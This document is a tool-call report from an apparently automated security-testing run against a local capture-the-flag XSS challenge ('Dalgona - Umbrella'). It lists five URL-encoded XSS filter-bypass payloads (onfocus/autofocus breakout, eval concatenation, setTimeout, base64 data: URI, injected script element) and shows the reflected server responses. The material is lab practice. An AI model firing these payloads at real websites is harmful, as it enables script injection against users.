# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: eval_atob_datauri_xss_bypass
- **Call ID**: 3ETRucYKP86qg7nOoQL4pfaSgD7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32830
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%20onfocus%3D%22eval('al'%2B'ert(%5C%27XSS%5C%27)')%22%20autofocus%3D%22
    /page?name=%22%20onfocus%3D%22setTimeout('alert(%5C%27XSS%5C%27)',0)%22%20autofocus%3D%22
    /page?name=%22%20onfocus%3D%22window.location%3D'data:text/html,%3Cscript%3Ealert(%5C%27XSS%5C%27)%3C/script%3E'%22%20autofocus%3D%22
    /page?name=%22%20onfocus%3D%22document.location%3D'data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4n%22%20autofocus%3D%22
    /page?name=%22%20onfocus%3D%22var%20s%3Ddocument.createElement('script');s.textContent%3D'alert(%5C%27XSS%5C%27)';document.body.appendChild(s)%22%20autofocus%3D%22
redirect-times: 0
regexp-match: (?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/5] /page?name=%22%20onfocus%3D%22window.location%3D'data:text/html,%3Cscript%3Ealert(%5C%27XSS%5C%27)%3C/script%3E'%22%20autofocus%3D%22 -> Status: 200, Size: 816 bytes
[info] [1/5] /page?name=%22%20onfocus%3D%22eval('al'%2B'ert(%5C%27XSS%5C%27)')%22%20autofocus%3D%22 -> Status: 200, Size: 1043 bytes
[info] [4/5] /page?name=%22%20onfocus%3D%22document.location%3D'data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4n%22%20autofocus%3D%22 -> Status: 200, Size: 1099 bytes
[info] [5/5] /page?name=%22%20onfocus%3D%22var%20s%3Ddocument.createElement('script');s.textContent%3D'alert(%5C%27XSS%5C%27)';document.body.appendChild(s)%22%20autofocus%3D%22 -> Status: 200, Size: 1116 bytes
[info] [2/5] /page?name=%22%20onfocus%3D%22setTimeout('alert(%5C%27XSS%5C%27)',0)%22%20autofocus%3D%22 -> Status: 200, Size: 1048 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)' in response
[info] Request #5: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)' in response
[info] Request #5: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3523193354.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=%22%20onfocus%3D%22window.location%3D'data:text/html,%3Cscript%3Ealert(%5C%27XSS%5C%27)%3C/script%3E'%22%20autofocus%3D%22
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:13:17 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%20onfocus%3D%22eval('al'%2B'ert(%5C%27XSS%5C%27)')%22%20autofocus%3D%22
Status: 200
Size: 1043 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:13:19 GMT
Content-Length: 1043


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > " onfocus="eval('al'+'ert(\'XSS\')')" autofocus=">
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                 ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > " onfocus="eval('al'+'ert(\'XSS\')')" autofocus=">
  25 |                 </form>
  26 |             </div>


--- Request #4 ---
Path: /page?name=%22%20onfocus%3D%22document.location%3D'data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4n%22%20autofocus%3D%22
Status: 200
Size: 1099 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:13:19 GMT
Content-Length: 1099


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > " onfocus="document.location='data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4n" autofocus=">
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                 ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > " onfocus="document.location='data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4n" autofocus=">
  25 |                 </form>
  26 |             </div>


--- Request #5 ---
Path: /page?name=%22%20onfocus%3D%22var%20s%3Ddocument.createElement('script');s.textContent%3D'alert(%5C%27XSS%5C%27)';document.body.appendChild(s)%22%20autofocus%3D%22
Status: 200
Size: 1116 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:13:19 GMT
Content-Length: 1116


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > " onfocus="var s=document.createElement('script');s.textContent='alert(\'XSS\')';document.body.appendChild(s)" autofocus=">
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                 ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > " onfocus="var s=document.createElement('script');s.textContent='alert(\'XSS\')';document.body.appendChild(s)" autofocus=">
  25 |                 </form>
  26 |             </div>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > " onfocus="var s=document.createElement('script');s.textContent='alert(\'XSS\')';document.body.appendChild(s)" autofocus=">
                                                                                                                                                           ^~~~~~                                                   
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #2 ---
Path: /page?name=%22%20onfocus%3D%22setTimeout('alert(%5C%27XSS%5C%27)',0)%22%20autofocus%3D%22
Status: 200
Size: 1048 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:13:19 GMT
Content-Length: 1048


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > " onfocus="setTimeout('alert(\'XSS\')',0)" autofocus=">
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                 ^~~~~~                                                                                                    
  24 |                     <input type=text name=name placeholder="Enter your name..." > " onfocus="setTimeout('alert(\'XSS\')',0)" autofocus=">
  25 |                 </form>
  26 |             </div>


Regexp Match [(?i)(flag|success|correct|congratulations|\{.*\}|Let the game begin|alert)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > " onfocus="setTimeout('alert(\'XSS\')',0)" autofocus=">
                                                                                                                 ^~~~~~                         
  25 |                 </form>
  26 |             </div>
  27 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=%22%20onfocus%3D%22window.location...   200      816       
[info] 1      /page?name=%22%20onfocus%3D%22eval('al'%2B'er...   200      1043      
[info] 4      /page?name=%22%20onfocus%3D%22document.locati...   200      1099      
[info] 5      /page?name=%22%20onfocus%3D%22var%20s%3Ddocum...   200      1116      
[info] 2      /page?name=%22%20onfocus%3D%22setTimeout('ale...   200      1048      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
